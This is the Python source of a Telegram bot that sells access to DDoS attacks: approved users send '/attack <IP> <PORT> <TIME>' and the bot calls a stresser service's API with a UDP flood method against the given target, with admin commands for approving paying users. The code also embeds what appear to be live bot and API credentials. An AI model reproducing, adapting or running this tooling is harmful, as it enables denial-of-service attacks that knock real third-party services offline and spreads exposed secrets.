import telebot
import datetime
import os
import logging
import time
import requests
import threading

# Configure logging
logging.basicConfig(filename='bot.log', level=logging.DEBUG, format='%(asctime)s - %(levelname)s - %(message)s')

# Insert your Telegram bot token here
bot = telebot.TeleBot('8632384873:AAGWY5XppXNIjhvYlGbi2y4TwRF-FG0mMNs')
# Owner and admin user IDs
owner_id = "6281757332"
admin_ids = ["10"]

# File to store allowed user IDs
USER_FILE = "users.txt"

# ========= API CONFIGURATION =========
API_URL = "https://satellitestress.st/api/v1/attack/start"
API_KEY = "sk_live_2003892d0f07f1bf1dae6fcef33678b73d0fdac68dcf0f3e71f1873de9b2a705"
METHOD = "UDP-BIG"

# Dictionary to store last attack time
user_last_attack = {}

# Function to read user IDs from the file
def read_users():
    try:
        with open(USER_FILE, "r") as file:
            return [line.split()[0] for line in file.readlines()]
    except FileNotFoundError:
        return []

# Read allowed user IDs
allowed_user_ids = read_users()

# Function to log command to the file
def log_command(user_id, target, port, duration):
    user_info = bot.get_chat(user_id)
    username = "@" + user_info.username if user_info.username else f"UserID: {user_id}"
    
    with open("log.txt", "a") as file:
        file.write(f"Username: {username}\nTarget: {target}\nPort: {port}\nTime: {duration}\n\n")

# ========= API CALL FUNCTION =========
def call_api(target, port, duration):
    """
    Call the satellite stress API to launch attack
    Format: https://satellitestress.st/api/v1/attack/start?key=API_KEY&host=IP&port=PORT&time=TIME&method=UDP-BIG
    """
    try:
        # Build URL with all parameters
        url = f"{API_URL}?key={API_KEY}&host={target}&port={port}&time={duration}&method={METHOD}"
        
        # Add browser headers to avoid blocking
        headers = {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Accept': 'application/json, text/plain, */*',
            'Accept-Language': 'en-US,en;q=0.9',
            'Referer': 'https://satellitestress.st/',
            'Origin': 'https://satellitestress.st'
        }
        
        # Log API call (for debugging)
        logging.info(f"[API] Calling: {API_URL} with target={target}, port={port}, time={duration}")
        
        # Make the API request
        response = requests.get(url, headers=headers, timeout=30)
        
        # Log response
        logging.info(f"[API] Response Status: {response.status_code}")
        logging.info(f"[API] Response Body: {response.text[:500] if response.text else 'Empty'}")
        
        # Parse JSON response
        if response.status_code == 200:
            try:
                data = response.json()
                if data.get("success") == True:
                    attack_id = data.get("attackId", "N/A")
                    return True, f"✅ Attack launched! ID: {attack_id}"
                else:
                    return False, f"API Error: {data.get('message', 'Unknown error')}"
            except:
                return True, "✅ Attack sent successfully!"
        else:
            return False, f"HTTP Error: {response.status_code}"
            
    except requests.exceptions.Timeout:
        logging.error("[API] Request timeout")
        return False, "Request timeout"
    except requests.exceptions.ConnectionError:
        logging.error("[API] Connection error")
        return False, "Connection failed"
    except Exception as e:
        logging.error(f"[API] Error: {e}")
        return False, str(e)

# ========= TASK THREAD FOR ASYNC ATTACK =========
def run_api_attack(message, target, port, duration):
    """Run attack using API in a separate thread"""
    # Call the API
    success, result = call_api(target, port, duration)
    
    if success:
        # Attack completed successfully
        bot.send_message(
            message.chat.id,
            f"✅ **Attack Completed!** ✅\n\n"
            f"🎯 **Target:** `{target}:{port}`\n"
            f"⏱️ **Duration:** `{duration}` seconds\n"
            f"🔧 **Method:** `{METHOD}`\n"
            f"📊 **Status:** {result}",
            parse_mode='Markdown'
        )
        logging.info(f"Attack completed: {target}:{port} for {duration}s by {message.chat.id}")
    else:
        # Attack failed
        bot.send_message(
            message.chat.id,
            f"❌ **Attack Failed!** ❌\n\n"
            f"🎯 **Target:** `{target}:{port}`\n"
            f"⚠️ **Error:** {result}\n\n"
            f"Please try again later or contact admin.",
            parse_mode='Markdown'
        )
        logging.error(f"Attack failed for {message.chat.id}: {result}")

# Function to handle the reply when users run the attack command
def start_attack_reply(message, target, port, time_duration):
    user_info = message.from_user
    username = user_info.username if user_info.username else user_info.first_name

    response = (
        f"🚀 **Attack Initiated!** 🚀\n\n"
        f"🎯 **Target IP:** `{target}`\n"
        f"🔌 **Port:** `{port}`\n"
        f"⏳ **Duration:** `{time_duration}` seconds\n"
        f"🔧 **Method:** `{METHOD}`\n"
        f"👤 **By:** @{username}\n\n"
        f"💥 **Sending attack packets...**"
    )
    bot.reply_to(message, response, parse_mode='Markdown')

# Handler for /attack command
@bot.message_handler(commands=['attack'])
def handle_attack(message):
    user_id = str(message.chat.id)
    
    # Check if user is authorized
    if user_id in allowed_user_ids or user_id == owner_id or user_id in admin_ids:
        
        # Check cooldown
        current_time = time.time()
        last_attack_time = user_last_attack.get(user_id, 0)
        wait_time = 60 - (current_time - last_attack_time)
        
        if wait_time > 0:
            response = f"⏳ **Cooldown Active!**\nPlease wait `{wait_time:.0f}` seconds before next attack."
            bot.reply_to(message, response, parse_mode='Markdown')
            return
        
        # Parse command
        command = message.text.split()
        if len(command) == 4:
            target = command[1]
            
            try:
                port = int(command[2])
                time_duration = int(command[3])
            except ValueError:
                response = "❌ **Invalid format!**\nPort and time must be numbers.\n\nUsage: `/attack <IP> <PORT> <TIME>`"
                bot.reply_to(message, response, parse_mode='Markdown')
                return
            
            # Validate inputs
            if time_duration > 240:
                response = "❌ **Error:** Maximum attack time is 240 seconds (3 minutes)."
                bot.reply_to(message, response)
                return
            
            if time_duration < 10:
                response = "❌ **Error:** Minimum attack time is 10 seconds."
                bot.reply_to(message, response)
                return
            
            if port < 1 or port > 65535:
                response = "❌ **Error:** Invalid port number. Port must be between 1 and 65535."
                bot.reply_to(message, response)
                return
            
            # Start the attack
            user_last_attack[user_id] = current_time
            log_command(user_id, target, port, time_duration)
            start_attack_reply(message, target, port, time_duration)
            
            # Run attack in background thread
            attack_thread = threading.Thread(
                target=run_api_attack,
                args=(message, target, port, time_duration),
                daemon=True
            )
            attack_thread.start()
            
        else:
            response = "⚠️ **Usage:** `/attack <IP> <PORT> <TIME>`\n\nExample: `/attack 85.234.91.228 80 60`"
            bot.reply_to(message, response, parse_mode='Markdown')
    else:
        # Unauthorized user
        response = (
            "🚫 **Unauthorized Access!** 🚫\n\n"
            "❌ You don't have permission to use this bot.\n\n"
            "📝 **To get access:**\n"
            "• Contact the owner or an admin\n"
            "• Purchase access to unlock features\n\n"
            f"👑 **Owner ID:** `{owner_id}`"
        )
        bot.reply_to(message, response, parse_mode='Markdown')

# Command to approve users (admin only)
@bot.message_handler(commands=['approveuser'])
def approve_user(message):
    user_id = str(message.chat.id)
    if user_id == owner_id or user_id in admin_ids:
        command = message.text.split()
        if len(command) >= 2:
            user_to_approve = command[1]
            duration = command[2] if len(command) >= 3 else "permanent"
            
            if user_to_approve not in allowed_user_ids:
                allowed_user_ids.append(user_to_approve)
                with open(USER_FILE, "a") as file:
                    file.write(f"{user_to_approve} {duration}\n")
                response = f"✅ **User Approved!**\nUser `{user_to_approve}` has been approved for {duration}."
                logging.info(f"User {user_to_approve} approved by {user_id}")
            else:
                response = f"❌ **User Already Approved!**\nUser `{user_to_approve}` is already in the list."
        else:
            response = "⚠️ **Usage:** `/approveuser <user_id> <duration>`\nExample: `/approveuser 123456789 permanent`"
    else:
        response = "❌ **Permission Denied!**\nOnly admins can approve users."
    bot.send_message(message.chat.id, response, parse_mode='Markdown')

# Command to remove users (admin only)
@bot.message_handler(commands=['removeuser'])
def remove_user(message):
    user_id = str(message.chat.id)
    if user_id == owner_id or user_id in admin_ids:
        command = message.text.split()
        if len(command) == 2:
            user_to_remove = command[1]
            if user_to_remove in allowed_user_ids:
                allowed_user_ids.remove(user_to_remove)
                # Update the users file
                with open(USER_FILE, "w") as file:
                    for user in allowed_user_ids:
                        file.write(f"{user}\n")
                response = f"🗑️ **User Removed!**\nUser `{user_to_remove}` has been removed successfully."
                logging.info(f"User {user_to_remove} removed by {user_id}")
            else:
                response = f"❌ **User Not Found!**\nUser `{user_to_remove}` is not in the approved list."
        else:
            response = "⚠️ **Usage:** `/removeuser <user_id>`\nExample: `/removeuser 123456789`"
    else:
        response = "❌ **Permission Denied!**\nOnly admins can remove users."
    bot.send_message(message.chat.id, response, parse_mode='Markdown')

# Command to list all users (admin only)
@bot.message_handler(commands=['users'])
def list_users(message):
    user_id = str(message.chat.id)
    if user_id == owner_id or user_id in admin_ids:
        if allowed_user_ids:
            user_list = "\n".join([f"• `{user}`" for user in allowed_user_ids])
            response = f"📋 **Approved Users List**\n\n{user_list}\n\n📊 **Total:** `{len(allowed_user_ids)}` users"
        else:
            response = "📋 **No Users Found**\n\nNo approved users yet."
        bot.send_message(message.chat.id, response, parse_mode='Markdown')
    else:
        response = "❌ **Permission Denied!**\nOnly admins can view user list."
        bot.reply_to(message, response)

# Command to check bot status (admin only)
@bot.message_handler(commands=['status'])
def status_command(message):
    user_id = str(message.chat.id)
    if user_id == owner_id or user_id in admin_ids:
        response = (
            f"🤖 **Bot Status**\n\n"
            f"📡 **Status:** `Online` ✅\n"
            f"👥 **Approved Users:** `{len(allowed_user_ids)}`\n"
            f"👑 **Owner:** `{owner_id}`\n"
            f"🛡️ **Admins:** {len(admin_ids)}\n"
            f"⏰ **Cooldown:** `60` seconds\n"
            f"⚡ **Max Attack Time:** `180` seconds\n"
            f"🔧 **Attack Method:** `{METHOD}`\n"
            f"📡 **API:** `{API_URL}`\n\n"
            f"✅ Bot is ready for action!"
        )
        bot.reply_to(message, response, parse_mode='Markdown')
    else:
        response = "❌ **Permission Denied!**\nOnly admins can check bot status."
        bot.reply_to(message, response)

# Start command
@bot.message_handler(commands=['start'])
def start_command(message):
    response = (
        f"🎉 **Welcome to Attack Bot!** 🎉\n\n"
        f"⚡ **Powerful Layer 4 Attack Tool**\n"
        f"🔧 **Method:** `{METHOD}`\n\n"
        f"📝 **Available Commands:**\n"
        f"• `/attack <IP> <PORT> <TIME>` - Start attack\n"
        f"• `/myinfo` - Check your account info\n"
        f"• `/start` - Show this message\n\n"
        f"📌 **Example:**\n"
        f"`/attack 85.234.91.228 80 60`\n\n"
        f"👑 **Need access?** Contact owner: `{owner_id}`"
    )
    bot.send_message(message.chat.id, response, parse_mode='Markdown')

# Myinfo command
@bot.message_handler(commands=['myinfo'])
def myinfo_command(message):
    user_id = str(message.chat.id)
    user_info = message.from_user
    username = user_info.username if user_info.username else user_info.first_name
    
    if user_id in allowed_user_ids or user_id == owner_id or user_id in admin_ids:
        response = (
            f"🔑 **Your Account Information**\n\n"
            f"👤 **Username:** @{username}\n"
            f"🆔 **User ID:** `{user_id}`\n"
            f"✅ **Status:** `Approved`\n"
            f"⏰ **Cooldown:** `60` seconds between attacks\n"
            f"⚡ **Max Attack:** `180` seconds\n"
            f"🔧 **Method:** `{METHOD}`\n\n"
            f"💪 Ready to launch attacks!"
        )
    else:
        response = (
            f"🚫 **No Access** 🚫\n\n"
            f"👤 **Username:** @{username}\n"
            f"🆔 **User ID:** `{user_id}`\n"
            f"❌ **Status:** `Not Approved`\n\n"
            f"📝 **To get access:**\n"
            f"Contact owner: `{owner_id}`"
        )
    bot.send_message(message.chat.id, response, parse_mode='Markdown')

# Start polling with error handling
def start_polling():
    print("=" * 50)
    print("🤖 ATTACK BOT STARTED")
    print(f"📡 API Endpoint: {API_URL}")
    print(f"🔧 Method: {METHOD}")
    print(f"👥 Loaded Users: {len(allowed_user_ids)}")
    print(f"👑 Owner: {owner_id}")
    print(f"🛡️ Admins: {admin_ids}")
    print("=" * 50)
    
    while True:
        try:
            bot.polling(none_stop=True, interval=0)
        except Exception as e:
            logging.error(f"Polling error: {e}")
            print(f"⚠️ Error: {e}")
            time.sleep(5)

if __name__ == "__main__":
    start_polling()